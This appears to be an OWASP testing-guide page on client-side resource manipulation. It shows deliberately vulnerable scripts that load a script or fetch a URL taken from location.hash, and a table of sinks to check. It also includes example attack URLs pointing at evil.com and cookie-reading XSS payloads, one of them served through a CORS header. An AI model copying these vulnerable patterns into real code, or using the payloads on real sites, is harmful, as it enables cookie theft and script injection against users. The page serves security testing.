# Client-side Resource Manipulation

|ID          |
|------------|
|WSTG-CLNT-06|

## Summary

A client-side resource manipulation vulnerability is an input validation flaw. It occurs when an application accepts user-controlled input that specifies the path of a resource such as the source of an iframe, JavaScript, or the target of a `fetch()` or `XMLHttpRequest` call. This vulnerability consists of the ability to control the URLs that link to some resources present in a web page. The impact of this vulnerability varies, and it is usually adopted to conduct XSS attacks. This vulnerability makes it is possible to interfere with the expected application's behavior by causing it to load and render malicious objects.

The following JavaScript code shows a possible vulnerable script in which an attacker is able to control the `location.hash` (source) which reaches the attribute `src` of a script element. This particular case leads to a XSS attack as external JavaScript could be injected.

```html
<script>
    var d=document.createElement("script");
    if(location.hash.slice(1)) {
        d.src = location.hash.slice(1);
    }
    document.body.appendChild(d);
</script>
```

An attacker could target a victim by causing them to visit this URL:

`www.victim.com/#https://evil.com/js.js`

Where `js.js` contains:

```js
alert(document.cookie)
```

This would cause the alert to pop up on the victim's browser.

A more damaging scenario involves the possibility of controlling the URL called in a CORS request. Since CORS allows the target resource to be accessible by the requesting domain through a header-based approach, the attacker may ask the target page to load malicious content from its own website.

Here is an example of a vulnerable page:

```html
<b id="p"></b>
<script>
    fetch(location.hash.slice(1))
        .then(function (response) {
            return response.ok ? response.text() : Promise.reject(response.status);
        })
        .then(function (text) {
            document.getElementById('p').innerHTML = text;
        });
</script>
```

The `location.hash` is controlled by user input and is used for requesting an external resource, which will then be reflected through the construct `innerHTML`. An attacker could ask a victim to visit the following URL:

`www.victim.com/#https://evil.com/html.html`

With the payload handler for `html.html`:

```html
<?php
header('Access-Control-Allow-Origin: https://www.victim.com');
?>
<img src="x" onerror="alert(document.cookie)">
```

The payload uses an event handler because browsers do not run a `<script>` element that is inserted through `innerHTML`.

## Test Objectives

- Identify sinks with weak input validation.
- Assess the impact of the resource manipulation.

## How to Test

To manually check for this type of vulnerability, identify whether the application employs inputs without correctly validating them. If so, these inputs are under the control of the user and could be used to specify external resources. Since there are many resources that could be included in the application (such as images, video, objects, CSS, and iframes), the client-side scripts that handle the associated URLs should be investigated for potential issues.

The following table shows possible injection points (sink) that should be checked:

| Resource Type   | Tag/Method                                | Sink   |
| --------------- | ----------------------------------------- | ------ |
| Frame           | iframe                                    | src    |
| Link            | a                                         | href   |
| AJAX Request    | `xhr.open(method, [url], true);` | URL    |
| CSS             | link                                      | href   |
| Image           | img                                       | src    |
| Object          | object                                    | data   |
| Script          | script                                    | src    |

The most interesting ones are those that allow to an attacker to include client-side code (for example JavaScript) that could lead to XSS vulnerabilities.
